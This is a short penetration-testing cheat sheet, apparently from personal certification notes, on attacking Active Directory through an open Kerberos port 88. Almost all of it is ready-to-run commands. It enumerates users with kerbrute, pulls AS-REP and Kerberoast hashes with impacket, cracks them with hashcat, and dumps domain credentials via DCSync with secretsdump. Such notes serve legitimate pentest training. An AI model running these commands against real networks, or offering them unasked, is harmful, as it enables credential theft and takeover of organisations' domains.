# 🎫 Port 88 — Kerberos is Open (Active Directory!)

> If port 88 is open, **you're dealing with Active Directory.** This is your door to the domain.

---

## Step 1: Enumerate the Domain
```bash
nmap -sC -sV -p88 <TARGET>
# The domain name is usually in the Kerberos service info
```
Add to `/etc/hosts`:
```bash
echo "<TARGET_IP> <DOMAIN> <DC_HOSTNAME>" | sudo tee -a /etc/hosts
```

## Step 2: User Enumeration (No Creds Needed)
```bash
kerbrute userenum -d <DOMAIN> --dc <TARGET> /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt

# Smaller targeted list
kerbrute userenum -d <DOMAIN> --dc <TARGET> users.txt
```

## Step 3: AS-REP Roasting (No Creds Needed!)
```bash
# Find accounts without Kerberos pre-auth
impacket-GetNPUsers <DOMAIN>/ -usersfile users.txt -no-pass -dc-ip <TARGET>

# Crack the hash
hashcat -m 18200 asrep_hash.txt /usr/share/wordlists/rockyou.txt
```

## Step 4: Kerberoasting (Need Valid Creds)
```bash
# Find service accounts with SPNs
impacket-GetUserSPNs <DOMAIN>/<USER>:<PASS> -dc-ip <TARGET> -request

# Crack the TGS hash
hashcat -m 13100 tgs_hash.txt /usr/share/wordlists/rockyou.txt
```

## Step 5: Full AD Attack Path
Once you have creds, go to the full AD playbook:
1. **BloodHound** → [[BloodHound|Pentest-Notes-Active-Directory-Pentesting-Bloodhound]]
2. **ACL Abuse** → [[ACL Abuse|Pentest-Notes-Active-Directory-Pentesting-Ad-Acl-Abuse]]
3. **ADCS** → [[ADCS|Pentest-Notes-Active-Directory-Pentesting-Acds]]
4. **DCSync** → `impacket-secretsdump <DOMAIN>/<USER>:<PASS>@<TARGET>`

> 📖 **Detailed notes:** [[Kerberos|Pentest-Notes-Protocols-And-Services-Port-88-Or-Kerberos]] · [[Attacking Kerberos|Pentest-Notes-Active-Directory-Pentesting-Attacking-Kerberos]] · [[Kerberoast Cheatsheet|Resources-Cheat-Sheets-Kerberoast]] · [[AD Pentesting|Pentest-Notes-Active-Directory-Pentesting]] · [[CPTS AD Notes|My-Certifications-Cpts-Notes-Active-Directory-Enumeration-And-Attacks]]
